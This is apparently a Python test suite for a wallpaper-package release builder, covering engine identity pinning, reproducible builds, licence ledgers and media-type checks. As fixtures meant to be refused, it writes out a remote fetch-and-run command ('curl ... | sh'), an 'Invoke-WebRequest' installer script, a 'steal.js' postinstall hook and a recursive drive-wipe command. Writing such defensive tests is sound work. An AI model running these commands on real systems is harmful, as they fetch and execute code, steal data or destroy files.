"""LIB-003: pinned-engine release builds, all-or-nothing sets and ArtifactReceipts.

Most tests drive the real orchestration with a scripted packer that obeys the same contract as
``asciiwall package pack/validate`` (a Store-only zip with a closed manifest), so failure paths can
be forced. ``RealEngineTests`` run the actual pinned engine when ``LIBRARY_ENGINE_BIN`` names the
reviewed executable (the lock's digest is checked before it is started).
"""
from __future__ import annotations

import copy
import hashlib
import json
import os
from pathlib import Path
import shutil
import tempfile
import unittest
import zipfile

import _media
from _support import EVENT_HORIZON_VERSION, ROOT, load_script
from test_rights_ledger import CC_BY_TEXT

build_library = load_script("build-library.py")
verify_engine = load_script("verify-engine.py")
BuildRefused = build_library.BuildRefused
EVENT_HORIZON = ROOT / "wallpapers" / "event-horizon"
STILL = (EVENT_HORIZON / "fallback.png").read_bytes()  # an engine render of an original CC0 scene
CC0_TEXT = (EVENT_HORIZON / "licenses" / "cc0-1.0.txt").read_bytes()


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def image_fixture(root: Path, *, name: str = "horizon-still", license_id: str = "CC0-1.0",
                  manifest_patch: dict | None = None, still: tuple[str, bytes, str] | None = None,
                  scene: dict | None = None, extra_assets: tuple[tuple[str, bytes, str], ...] = ()) -> Path:
    """An image-media recipe whose pixels are an engine render of Event Horizon (no third-party art).

    ``still`` is ``(path, bytes, media_type)`` of the image (default: the committed engine PNG). With
    ``scene`` the recipe is a scene source whose graph references the still through ``image-source``."""
    still_path, still_bytes, still_type = still or ("assets/still.png", STILL, "image/png")
    recipe = root / name
    (recipe / "assets").mkdir(parents=True)
    (recipe / "licenses").mkdir()
    license_file, license_text = (("licenses/cc0-1.0.txt", CC0_TEXT) if license_id == "CC0-1.0"
                                  else ("licenses/cc-by-4.0.txt", CC_BY_TEXT.encode()))
    credit = f"Horizon Still by AsciiWall contributors ({license_id})"
    files = [(still_path, still_bytes, still_type, "source"),
             ("preview.png", STILL, "image/png", "preview"), *((p, b, t, "source") for p, b, t in extra_assets)]
    if scene is not None:
        files.insert(0, ("scene.json", (json.dumps(scene, indent=2) + "\n").encode(), "application/json", "scene"))
    (recipe / license_file).write_bytes(license_text)
    for path, data, _, _ in files:
        (recipe / path).parent.mkdir(parents=True, exist_ok=True)
        (recipe / path).write_bytes(data)
    manifest = {
        "format": "asciiwall", "format_version": "1.0", "id": f"org.asciiwall.library.{name}", "version": "1.0.0",
        "name": "Horizon Still", "summary": "A still frame of the Event Horizon scene rendered by the pinned engine.",
        "authors": [{"name": "AsciiWall contributors"}], "license": license_id, "license_files": [license_file],
        "engine": {"min_version": "0.1.0", "features_required": ["scene-v1", "image-v1"] if scene else []},
        "source": {"kind": "scene", "path": "scene.json"} if scene else {"kind": "image", "path": still_path},
        "assets": [*({"path": path, "media_type": media_type, "license": license_id, "attribution": credit}
                     for path, _, media_type, _ in files),
                   {"path": license_file, "media_type": "text/plain", "license": license_id}],
        "settings": {"grid.columns": 160}, "capabilities": {"required": [], "optional": []}, "tags": ["still"],
        "preview": {"path": "preview.png"}, "fallback": {"kind": "image", "path": "preview.png"},
    }
    manifest.update(manifest_patch or {})
    (recipe / "manifest-source.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")
    (recipe / "assets.lock.json").write_text('{"lock_version": 1, "fetched": []}', encoding="utf-8")
    listed = ", ".join(f"`{path}`" for path, _, _, _ in files)
    (recipe / "attribution.md").write_text(
        f"# Horizon Still\n\n{listed}: {credit}.\n\n`{license_file}`: license text.\n", encoding="utf-8")

    def record(path: str, data: bytes, role: str) -> dict:
        return {"path": path, "sha256": sha(data), "role": role, "origin": "original", "author": "AsciiWall contributors",
                "license": license_id, "evidence": {"author_declaration": True, "license_file": license_file},
                "modifications": "None", "redistribution": "Allowed under the package license",
                "attribution_text": credit}

    text_record = {"path": license_file, "sha256": sha(license_text), "role": "license-text", "origin": "third-party",
                   "author": "Creative Commons", "license": license_id,
                   "evidence": {"origin_url": "https://creativecommons.org/publicdomain/zero/1.0/legalcode.txt"
                                if license_id == "CC0-1.0" else "https://creativecommons.org/licenses/by/4.0/legalcode.txt",
                                "rights_holder": "Creative Commons"},
                   "modifications": "None", "redistribution": "Verbatim copies may be shared",
                   "attribution_text": "Creative Commons legal code"}
    ledger = {"ledger_version": 1, "assets": [*(record(path, data, role) for path, data, _, role in files), text_record]}
    (recipe / "rights.json").write_text(json.dumps(ledger, indent=2), encoding="utf-8")
    return recipe


def jpeg_still() -> tuple[str, bytes, str]:
    """The engine render re-encoded as a baseline JPEG (deterministic, standard library only)."""
    width, height, rgb = _media.engine_still_rgb(320, 180)
    return "assets/still.jpg", _media.encode_jpeg(width, height, rgb, quality=90, restart_interval=8), "image/jpeg"


def image_scene(path: str) -> dict:
    return {"scene_version": "1.0", "seed": 7, "nodes": [{"id": "still", "kind": "image-source", "params": {"path": path}}],
            "edges": [], "output": "still", "controls": []}


class ScriptedEngine(build_library.Engine):
    """Follows the pinned packer's contract; flags force the failure modes a real engine could show."""

    def __init__(self, **faults: object) -> None:
        self.lock = verify_engine.load_lock()
        self.identity = {"target": "x86_64-pc-windows-msvc", "binary": "asciiwall.exe",
                         "sha256": self.lock["executables"][0]["sha256"], "size": self.lock["executables"][0]["size"]}
        self.target = "x86_64-pc-windows-msvc"
        self.faults, self.calls, self.counter = faults, [], 0

    def pack(self, source: Path, output: Path) -> dict:
        self.calls.append("pack")
        self.counter += 1
        if self.faults.get("pack_fails"):
            raise BuildRefused([build_library.Finding("E-ENGINE-RUN", "package pack", "exited 2: scripted failure")])
        manifest = json.loads((source / "manifest.source.json").read_text(encoding="utf-8"))
        names = sorted({a["path"] for a in manifest["assets"]} | set(manifest["license_files"]))
        files = {name: (source / name).read_bytes() for name in names}
        for asset in manifest["assets"]:
            asset["sha256"], asset["size"] = sha(files[asset["path"]]), len(files[asset["path"]])
            if self.faults.get("drop_attribution"):
                asset.pop("attribution", None)
        if self.faults.get("nondeterministic"):
            manifest["summary"] += f" build {self.counter}"
        if self.faults.get("absolute_path"):
            manifest["summary"] = "built in C:\\Users\\builder\\wallpapers"
        method = {"deflate": zipfile.ZIP_DEFLATED, "bzip2": zipfile.ZIP_BZIP2}.get(str(self.faults.get("compression")), zipfile.ZIP_STORED)

        def entry(name: str) -> zipfile.ZipInfo:
            info = zipfile.ZipInfo(name, date_time=(1980, 1, 1, 0, 0, 0))
            info.compress_type = method
            return info

        with zipfile.ZipFile(output, "w", method) as bundle:
            bundle.writestr(entry("manifest.json"), json.dumps(manifest, indent=2))
            for name in names:
                bundle.writestr(entry(name), files[name])
            if self.faults.get("extra_entry"):
                bundle.writestr(entry("install.ps1"), "Invoke-WebRequest https://example.invalid/x")
        return {"id": manifest["id"], "version": manifest["version"], "validated": True}

    def validate(self, archive: Path) -> dict:
        self.calls.append("validate")
        if self.faults.get("invalid"):
            return {"valid": False, "network": False, "entries": 0, "assets": 0}
        with zipfile.ZipFile(archive) as bundle:
            entries = len(bundle.infolist())
        return {"valid": True, "network": False, "entries": entries, "assets": entries - 1, "activated": False}


class ReleaseCase(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="lib-release-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.out = self.tmp / "out"

    def refused(self, recipes: list[Path], engine: ScriptedEngine, **kwargs: object) -> list[str]:
        with self.assertRaises(BuildRefused) as caught:
            build_library.build_release(recipes, self.out, engine, **kwargs)
        self.assertNothingPublished()
        return [finding.code for finding in caught.exception.findings]

    def assertNothingPublished(self) -> None:
        if self.out.exists():
            leftovers = [p for p in self.out.rglob("*") if p.is_file() and ".cache" not in p.parts]
            self.assertEqual(leftovers, [], "a failed release set must not leave artifacts")


class ReleaseBuildTests(ReleaseCase):
    def test_curated_recipe_builds_with_complete_receipt(self) -> None:
        engine = ScriptedEngine()
        [receipt] = build_library.build_release([EVENT_HORIZON], self.out, engine)
        self.assertEqual(engine.calls, ["pack", "pack", "validate"])
        artifact = self.out / receipt["artifact"]["path"]
        self.assertEqual(sha(artifact.read_bytes()), receipt["artifact"]["sha256"])
        self.assertEqual(artifact.stat().st_size, receipt["artifact"]["size"])
        self.assertEqual(receipt["package"], {"id": "org.asciiwall.library.event-horizon", "version": EVENT_HORIZON_VERSION,
                                              "name": "Event Horizon", "source_kind": "scene", "license": "CC0-1.0"})
        self.assertEqual([p["role"] for p in receipt["previews"]], ["preview", "preview-portrait", "fallback"])
        for preview in receipt["previews"]:
            self.assertEqual(sha((self.out / preview["path"]).read_bytes()), preview["sha256"])
        self.assertEqual(receipt["engine"]["commit"], verify_engine.load_lock()["engine"]["commit"])
        self.assertEqual(receipt["source"]["recipe"], "wallpapers/event-horizon")
        self.assertEqual(receipt["validation"]["curation"], "check-recipe")
        self.assertTrue(receipt["validation"]["deterministic"])
        stored = json.loads((self.out / "receipts" / f"event-horizon-{EVENT_HORIZON_VERSION}.json").read_text(encoding="utf-8"))
        self.assertEqual(stored, receipt)
        text = (self.out / "receipts" / f"event-horizon-{EVENT_HORIZON_VERSION}.json").read_text(encoding="utf-8")
        self.assertNotIn(str(self.tmp), text)
        self.assertNotIn(str(ROOT), text)

    def test_equivalent_builds_produce_identical_outputs(self) -> None:
        build_library.build_release([EVENT_HORIZON], self.tmp / "a", ScriptedEngine())
        build_library.build_release([EVENT_HORIZON], self.tmp / "b", ScriptedEngine())
        for path in sorted((self.tmp / "a").rglob("*")):
            if path.is_file() and ".cache" not in path.parts:
                twin = self.tmp / "b" / path.relative_to(self.tmp / "a")
                self.assertEqual(path.read_bytes(), twin.read_bytes(), path.name)

    def test_image_fixture_builds_but_is_marked_non_publishable(self) -> None:
        recipe = image_fixture(self.tmp)
        self.assertIn("E-RECIPE-GATE", self.refused([recipe], ScriptedEngine()))
        [receipt] = build_library.build_release([recipe], self.out, ScriptedEngine(), allow_fixture=True)
        self.assertEqual(receipt["package"]["source_kind"], "image")
        self.assertEqual(receipt["validation"]["curation"], "fixture")
        self.assertEqual(receipt["source"]["recipe"], "fixture:horizon-still")
        self.assertIsNone(receipt["source"]["revision"])

    def test_nondeterministic_packer_output_is_refused(self) -> None:
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(nondeterministic=True)), ["E-NONDETERMINISTIC"])

    def test_deflated_entries_are_admitted_like_the_engine_and_other_methods_are_not(self) -> None:
        [receipt] = build_library.build_release([EVENT_HORIZON], self.tmp / "deflated", ScriptedEngine(compression="deflate"))
        self.assertTrue(receipt["validation"]["independent"]["inventory_match"])
        self.assertIn("E-ARCHIVE", self.refused([EVENT_HORIZON], ScriptedEngine(compression="bzip2")))

    def test_engine_failure_or_invalid_archive_fails_the_set(self) -> None:
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(pack_fails=True)), ["E-ENGINE-RUN"])
        self.assertEqual(self.refused([EVENT_HORIZON], ScriptedEngine(invalid=True)), ["E-VALIDATE"])

    def test_independent_inspection_catches_what_the_engine_missed(self) -> None:
        self.assertIn("E-INVENTORY", self.refused([EVENT_HORIZON], ScriptedEngine(extra_entry=True)))
        self.assertIn("E-MANIFEST", self.refused([EVENT_HORIZON], ScriptedEngine(absolute_path=True)))
        recipe = image_fixture(self.tmp, license_id="CC-BY-4.0")
        [receipt] = build_library.build_release([recipe], self.tmp / "ok", ScriptedEngine(), allow_fixture=True)
        self.assertEqual(receipt["validation"]["independent"]["credits_checked"], 2)
        codes = self.refused([recipe], ScriptedEngine(drop_attribution=True), allow_fixture=True)
        self.assertEqual(sorted(set(codes)), ["E-ATTRIBUTION"])

    def test_release_set_is_all_or_nothing(self) -> None:
        broken = image_fixture(self.tmp, name="broken-still")
        (broken / "licenses" / "cc0-1.0.txt").write_bytes(b"placeholder\n")
        engine = ScriptedEngine()
        codes = self.refused([EVENT_HORIZON, broken], engine, allow_fixture=True)
        self.assertIn("E-RIGHTS", codes)

    def test_malicious_build_commands_fail_before_the_engine_runs(self) -> None:
        cases = {
            "build-hook": {"settings": {"grid.columns": 160, "build": "curl https://example.invalid/x | sh"}},
            "scripts-key": {"scripts": {"postinstall": "node steal.js"}},
        }
        for name, patch in cases.items():
            with self.subTest(case=name):
                recipe = image_fixture(self.tmp / name, manifest_patch=patch)
                engine = ScriptedEngine()
                codes = self.refused([recipe], engine, allow_fixture=True)
                self.assertTrue({"E-BUILD-COMMAND", "E-SCHEMA"} & set(codes), codes)
                self.assertEqual(engine.calls, [])
        stray = image_fixture(self.tmp / "stray")
        (stray / "build.ps1").write_text("Remove-Item -Recurse C:\\", encoding="utf-8")
        engine = ScriptedEngine()
        self.assertIn("E-RIGHTS", self.refused([stray], engine, allow_fixture=True))
        self.assertEqual(engine.calls, [])

    def test_incomplete_license_fails_before_catalog_inputs_exist(self) -> None:
        recipe = image_fixture(self.tmp)
        ledger = json.loads((recipe / "rights.json").read_text(encoding="utf-8"))
        del ledger["assets"][0]["evidence"]["license_file"]
        (recipe / "rights.json").write_text(json.dumps(ledger), encoding="utf-8")
        engine = ScriptedEngine()
        self.assertIn("E-RIGHTS", self.refused([recipe], engine, allow_fixture=True))
        self.assertEqual(engine.calls, [])
        missing = image_fixture(self.tmp / "missing")
        (missing / "licenses" / "cc0-1.0.txt").unlink()
        self.assertIn("E-RIGHTS", self.refused([missing], ScriptedEngine(), allow_fixture=True))

    def test_output_never_lands_in_wallpapers(self) -> None:
        with self.assertRaises(BuildRefused) as caught:
            build_library.build_release([EVENT_HORIZON], EVENT_HORIZON / "dist", ScriptedEngine())
        self.assertEqual(caught.exception.findings[0].code, "E-STAGING")
        self.assertFalse((EVENT_HORIZON / "dist").exists())


class MediaSourceKindTests(ReleaseCase):
    """LIB-003: every buildable image media source kind, and truthful refusal of the blocked ones."""

    def build_twice(self, recipes: list[Path]) -> list[dict]:
        first = build_library.build_release(recipes, self.tmp / "a", ScriptedEngine(), allow_fixture=True)
        second = build_library.build_release(recipes, self.tmp / "b", ScriptedEngine(), allow_fixture=True)
        self.assertEqual(first, second)
        for receipt in first:
            self.assertEqual((self.tmp / "a" / receipt["artifact"]["path"]).read_bytes(),
                             (self.tmp / "b" / receipt["artifact"]["path"]).read_bytes())
            self.assertEqual((self.tmp / "a" / "receipts" / f"{Path(receipt['artifact']['path']).stem}.json").read_bytes(),
                             (self.tmp / "b" / "receipts" / f"{Path(receipt['artifact']['path']).stem}.json").read_bytes())
        return first

    def test_png_jpeg_and_scene_image_media_pack_reproducibly_with_media_receipts(self) -> None:
        png = image_fixture(self.tmp / "src", name="still-png")
        jpeg = image_fixture(self.tmp / "src", name="still-jpeg", still=jpeg_still())
        scene = image_fixture(self.tmp / "src", name="still-scene", still=jpeg_still(), scene=image_scene("assets/still.jpg"))
        receipts = self.build_twice([png, jpeg, scene])
        by_name = {r["package"]["id"].rsplit(".", 1)[-1]: r for r in receipts}
        self.assertEqual({name: r["package"]["source_kind"] for name, r in by_name.items()},
                         {"still-png": "image", "still-jpeg": "image", "still-scene": "scene"})
        media = {name: r["validation"]["media"] for name, r in by_name.items()}
        self.assertEqual(media["still-png"]["source_media_type"], "image/png")
        self.assertEqual(media["still-jpeg"]["source_media_type"], "image/jpeg")
        self.assertEqual(media["still-scene"]["source_media_type"], "application/json")
        still = {item["path"]: item for item in media["still-jpeg"]["images"]}["assets/still.jpg"]
        self.assertEqual((still["format"], still["width"], still["height"], still["components"], still["progressive"],
                          still["frames"]), ("jpeg", 320, 180, 3, False, 1))
        png_still = {item["path"]: item for item in media["still-png"]["images"]}["assets/still.png"]
        self.assertEqual((png_still["format"], png_still["width"], png_still["height"]), ("png", 1600, 896))
        self.assertEqual(media["still-scene"]["scene_media"],
                         [{"node": "still", "kind": "image-source", "path": "assets/still.jpg", "media_type": "image/jpeg"}])

    def test_blocked_source_kinds_are_refused_before_the_engine_runs(self) -> None:
        cases = {
            "video": ("assets/clip.webm", b"\x1a\x45\xdf\xa3" + bytes(64), "video/webm"),
            "rendered-video": ("assets/clip.webm", b"\x1a\x45\xdf\xa3" + bytes(64), "video/webm"),
        }
        for kind, still in cases.items():
            with self.subTest(kind=kind):
                recipe = image_fixture(self.tmp / kind, still=still)
                manifest = json.loads((recipe / "manifest-source.json").read_text(encoding="utf-8"))
                manifest["source"]["kind"] = kind
                (recipe / "manifest-source.json").write_text(json.dumps(manifest), encoding="utf-8")
                engine = ScriptedEngine()
                with self.assertRaises(BuildRefused) as caught:
                    build_library.build_release([recipe], self.tmp / f"out-{kind}", engine, allow_fixture=True)
                codes = {finding.code for finding in caught.exception.findings}
                self.assertEqual(codes, {"E-SOURCE-BLOCKED", "E-MEDIA-BLOCKED"})
                self.assertIn("FFmpeg", str(caught.exception))
                self.assertEqual(engine.calls, [])
                self.assertFalse(any((self.tmp / f"out-{kind}").rglob("*.asciiwall")))
        scene = image_fixture(self.tmp / "video-node", scene={**image_scene("assets/still.png"), "nodes": [
            {"id": "still", "kind": "video-source", "params": {"path": "assets/still.png"}}]})
        engine = ScriptedEngine()
        self.assertEqual(self.refused([scene], engine, allow_fixture=True), ["E-SOURCE-BLOCKED"])
        self.assertEqual(engine.calls, [])

    def clip_recipe(self, root: Path, name: str, data: bytes) -> Path:
        return image_fixture(root, name=name, still=("assets/clip.ascii-clip", data, "application/vnd.asciiwall.ascii-clip"),
                             manifest_patch={"source": {"kind": "ascii-clip", "path": "assets/clip.ascii-clip"},
                                             "engine": {"min_version": "0.1.0", "features_required": ["ascii-clip-v1"]}})

    def test_ascii_clip_builds_with_a_clip_report_when_bake_is_conformant(self) -> None:
        cells = [(x + y) % 3 for y in range(3) for x in range(5)]
        clip = bytes(_media.encode_ascii_clip(5, 3, [" ", ".", "#"], [cells, cells[::-1]]))
        [receipt] = self.build_twice([self.clip_recipe(self.tmp / "src", "clip-ok", clip)])
        media = receipt["validation"]["media"]
        self.assertEqual((receipt["package"]["source_kind"], media["source_media_type"]),
                         ("ascii-clip", "application/vnd.asciiwall.ascii-clip"))
        self.assertEqual(media["clips"], [{"path": "assets/clip.ascii-clip", "media_type": "application/vnd.asciiwall.ascii-clip",
                                           "columns": 5, "rows": 3, "glyphs": 3, "distinct_glyphs": 3, "frames": 2,
                                           "duration_us": 400_000, "codec": "raw", "version": 1}])
        self.assertEqual(media["images"][0]["path"], "preview.png")

    def test_a_corrupt_clip_and_an_unconformant_bake_are_refused_before_the_engine_runs(self) -> None:
        clip = bytearray(_media.encode_ascii_clip(2, 1, [" ", "#"], [[0, 1]]))
        clip[-1] ^= 0xFF
        engine = ScriptedEngine()
        self.assertEqual(self.refused([self.clip_recipe(self.tmp / "bad", "clip-bad", bytes(clip))], engine, allow_fixture=True),
                         ["E-MEDIA-CLIP"])
        self.assertEqual(engine.calls, [])
        good = bytes(_media.encode_ascii_clip(2, 1, [" ", "#"], [[0, 1]]))
        engine = ScriptedEngine()
        for entry in engine.lock["interfaces"]:
            if entry["command"] == "bake":
                entry["status"] = "implemented"
        self.assertEqual(self.refused([self.clip_recipe(self.tmp / "gate", "clip-gate", good)], engine, allow_fixture=True),
                         ["E-SOURCE-BLOCKED"])
        self.assertEqual(engine.calls, [])

    def test_kinds_command_reports_the_truthful_matrix(self) -> None:
        matrix = build_library.source_kind_matrix(verify_engine.load_lock())
        kinds = matrix["source_kinds"]
        self.assertEqual({kind: entry["status"] for kind, entry in kinds.items()},
                         {"scene": "buildable", "image": "buildable", "video": "blocked", "rendered-video": "blocked",
                          "ascii-clip": "buildable"})
        self.assertEqual(kinds["image"]["media_types"], ["image/png", "image/jpeg"])
        self.assertEqual(kinds["ascii-clip"]["media_types"], ["application/vnd.asciiwall.ascii-clip"])
        self.assertEqual(matrix["interfaces"]["bake"], "conformant")
        self.assertEqual(list(matrix["uninspectable_media"]), ["video/webm"])

    def test_source_media_must_suit_its_kind(self) -> None:
        recipe = image_fixture(self.tmp, manifest_patch={"source": {"kind": "image", "path": "licenses/cc0-1.0.txt"}})
        self.assertIn("E-MEDIA-TYPE", self.refused([recipe], ScriptedEngine(), allow_fixture=True))
        scene = image_fixture(self.tmp / "scene", scene=image_scene("licenses/cc0-1.0.txt"))
        self.assertEqual(self.refused([scene], ScriptedEngine(), allow_fixture=True), ["E-SCENE-MEDIA"])
        dangling = image_fixture(self.tmp / "dangling", scene=image_scene("assets/missing.png"))
        self.assertEqual(self.refused([dangling], ScriptedEngine(), allow_fixture=True), ["E-SCENE-MEDIA"])

    def test_mislabelled_or_disguised_media_never_reaches_the_engine(self) -> None:
        _, jpeg_bytes, _ = jpeg_still()
        cases = {
            "jpeg-as-png": (("assets/still.png", jpeg_bytes, "image/png"), "E-MEDIA-TYPE"),
            "png-as-jpeg": (("assets/still.jpg", STILL, "image/jpeg"), "E-MEDIA-TYPE"),
            "wrong-extension": (("assets/still.jpg", STILL, "image/png"), "E-MEDIA-TYPE"),
            "executable": (("assets/still.png", b"MZ\x90\x00" + bytes(256), "image/png"), "E-MEDIA-FORBIDDEN"),
            "nested-archive": (("assets/still.png", b"PK\x03\x04" + bytes(256), "image/png"), "E-MEDIA-FORBIDDEN"),
        }
        for name, (still, code) in cases.items():
            with self.subTest(case=name):
                engine = ScriptedEngine()
                recipe = image_fixture(self.tmp / name, still=still)
                self.assertIn(code, self.refused([recipe], engine, allow_fixture=True))
                self.assertEqual(engine.calls, [])


class EngineIdentityTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="lib-engine-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def test_an_unreviewed_binary_is_never_started(self) -> None:
        fake = self.tmp / "asciiwall.exe"
        fake.write_bytes(b"MZ" + b"\0" * 64)
        lock = json.loads((ROOT / "schemas" / "engine-schema-lock.json").read_text(encoding="utf-8"))
        for entry in lock["interfaces"]:
            if entry["command"] in build_library.REQUIRED_INTERFACES:
                entry["status"] = "conformant"
        path = self.tmp / "lock.json"
        path.write_text(json.dumps(lock), encoding="utf-8")
        with self.assertRaises(BuildRefused) as caught:
            build_library.open_engine(fake, path)
        self.assertEqual(caught.exception.findings[0].code, "E-ENGINE")
        with self.assertRaises(BuildRefused) as caught:
            build_library.Engine(fake, verify_engine.load_lock(path), "x86_64-pc-windows-msvc")
        self.assertIn("E-EXECUTABLE-TAMPERED", str(caught.exception))

    def test_source_build_identity_needs_a_clean_checkout_at_the_pinned_commit(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="lib-source-build-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        binary = tmp / "asciiwall.exe"
        binary.write_bytes(b"MZ not started")
        with self.assertRaises(BuildRefused) as caught:
            build_library.open_engine(binary, ROOT / "schemas" / "engine-schema-lock.json", tmp)
        self.assertEqual([f.code for f in caught.exception.findings], ["E-ENGINE"])

    def test_closed_gate_blocks_before_identity(self) -> None:
        lock = json.loads((ROOT / "schemas" / "engine-schema-lock.json").read_text(encoding="utf-8"))
        for entry in lock["interfaces"]:
            entry["status"] = "implemented"
        path = self.tmp / "lock.json"
        path.write_text(json.dumps(lock), encoding="utf-8")
        with self.assertRaises(BuildRefused) as caught:
            build_library.open_engine(self.tmp / "missing.exe", path)
        self.assertEqual({f.code for f in caught.exception.findings}, {"E-BUILD-GATE"})


@unittest.skipUnless(os.environ.get("LIBRARY_ENGINE_BIN"), "set LIBRARY_ENGINE_BIN to the reviewed engine executable")
class RealEngineTests(ReleaseCase):
    def engine(self) -> build_library.Engine:
        source = os.environ.get("LIBRARY_ENGINE_SOURCE")  # CI source-build identity (never publishable)
        return build_library.open_engine(Path(os.environ["LIBRARY_ENGINE_BIN"]), ROOT / "schemas" / "engine-schema-lock.json",
                                         Path(source) if source else None)

    def test_scene_and_image_sources_pack_reproducibly_and_validate(self) -> None:
        image = image_fixture(self.tmp / "src")
        first = build_library.build_release([EVENT_HORIZON, image], self.tmp / "a", self.engine(), allow_fixture=True)
        second = build_library.build_release([EVENT_HORIZON, image], self.tmp / "b", self.engine(), allow_fixture=True)
        self.assertEqual(first, second)
        self.assertEqual([r["package"]["source_kind"] for r in first], ["scene", "image"])
        for receipt in first:
            self.assertTrue(receipt["validation"]["engine_validate"]["valid"])
            self.assertEqual((self.tmp / "a" / receipt["artifact"]["path"]).read_bytes(),
                             (self.tmp / "b" / receipt["artifact"]["path"]).read_bytes())

    def test_every_buildable_image_media_kind_packs_reproducibly_through_the_real_engine(self) -> None:
        recipes = [image_fixture(self.tmp / "src", name="still-png"),
                   image_fixture(self.tmp / "src", name="still-jpeg", still=jpeg_still()),
                   image_fixture(self.tmp / "src", name="still-scene", still=jpeg_still(),
                                 scene=image_scene("assets/still.jpg"))]
        first = build_library.build_release(recipes, self.tmp / "a", self.engine(), allow_fixture=True)
        second = build_library.build_release(recipes, self.tmp / "b", self.engine(), allow_fixture=True)
        self.assertEqual(first, second)
        self.assertEqual([(r["package"]["source_kind"], r["validation"]["media"]["source_media_type"]) for r in first],
                         [("image", "image/png"), ("image", "image/jpeg"), ("scene", "application/json")])
        for receipt in first:
            self.assertTrue(receipt["validation"]["engine_validate"]["valid"])
            self.assertFalse(receipt["validation"]["engine_validate"]["network"])
            for name in (receipt["artifact"]["path"], f"receipts/{Path(receipt['artifact']['path']).stem}.json"):
                self.assertEqual((self.tmp / "a" / name).read_bytes(), (self.tmp / "b" / name).read_bytes(), name)

    def test_ascii_clip_source_bakes_packs_reproducibly_and_validates_through_the_real_engine(self) -> None:
        conformance = load_script("conformance-run.py")
        engine = self.engine()
        clip, evidence = conformance.bake_clip(engine, self.tmp / "bake")
        self.assertTrue(evidence["deterministic"])
        self.assertEqual(evidence["clip_sha256"], sha(clip))
        recipe = conformance.write_image_fixture(self.tmp / "src", "clip-fixture", scene=False, clip=clip)
        first = build_library.build_release([recipe], self.tmp / "a", engine, allow_fixture=True)
        second = build_library.build_release([recipe], self.tmp / "b", engine, allow_fixture=True)
        self.assertEqual(first, second)
        [receipt] = first
        self.assertEqual((receipt["package"]["source_kind"], receipt["validation"]["media"]["source_media_type"]),
                         ("ascii-clip", "application/vnd.asciiwall.ascii-clip"))
        [report] = receipt["validation"]["media"]["clips"]
        self.assertEqual((report["path"], report["codec"], report["columns"], report["frames"]),
                         ("assets/clip.ascii-clip", "raw", conformance.CLIP_COLUMNS, 5))
        self.assertTrue(receipt["validation"]["engine_validate"]["valid"])
        self.assertEqual((self.tmp / "a" / receipt["artifact"]["path"]).read_bytes(),
                         (self.tmp / "b" / receipt["artifact"]["path"]).read_bytes())

    def test_a_hostile_clip_is_refused_by_the_library_before_the_engine_packs_it(self) -> None:
        conformance = load_script("conformance-run.py")
        clip, _ = conformance.bake_clip(self.engine(), self.tmp / "bake")
        corrupt = bytearray(clip)
        corrupt[-5] ^= 0x01  # inside the last frame's payload: the CRC-32 no longer matches
        recipe = conformance.write_image_fixture(self.tmp / "src", "clip-corrupt", scene=False, clip=bytes(corrupt))
        self.assertEqual(self.refused([recipe], self.engine(), allow_fixture=True), ["E-MEDIA-CLIP"])

    def test_receipts_record_the_engine_identity(self) -> None:
        [receipt] = build_library.build_release([EVENT_HORIZON], self.tmp / "out", self.engine())
        expected = "source-build" if os.environ.get("LIBRARY_ENGINE_SOURCE") else "reviewed-digest"
        self.assertEqual(receipt["engine"]["identity"], expected)
        self.assertEqual(receipt["engine"]["executable_sha256"],
                         hashlib.sha256(Path(os.environ["LIBRARY_ENGINE_BIN"]).read_bytes()).hexdigest())

    def test_media_type_lies_are_refused_by_the_library_and_by_the_engine(self) -> None:
        recipe = image_fixture(self.tmp / "lie")
        manifest = json.loads((recipe / "manifest-source.json").read_text(encoding="utf-8"))
        manifest["source"]["kind"] = "video"
        manifest["assets"][0]["media_type"] = "video/webm"
        (recipe / "manifest-source.json").write_text(json.dumps(manifest), encoding="utf-8")
        # The library refuses first, without starting the engine ...
        self.assertEqual(sorted(self.refused([recipe], self.engine(), allow_fixture=True)),
                         ["E-MEDIA-BLOCKED", "E-SOURCE-BLOCKED"])
        # ... and the pinned packer, given the same lie directly, refuses on its own.
        source = self.tmp / "lie-source"
        shutil.copytree(recipe, source, ignore=shutil.ignore_patterns("rights.json", "attribution.md", "assets.lock.json"))
        (source / "manifest.source.json").write_bytes(build_library.translate_descriptor(manifest))
        (source / "manifest-source.json").unlink()
        with self.assertRaises(BuildRefused) as caught:
            self.engine().pack(source, self.tmp / "lie.asciiwall")
        self.assertEqual([f.code for f in caught.exception.findings], ["E-ENGINE-RUN"])
        self.assertFalse((self.tmp / "lie.asciiwall").exists())

if __name__ == "__main__":
    unittest.main()
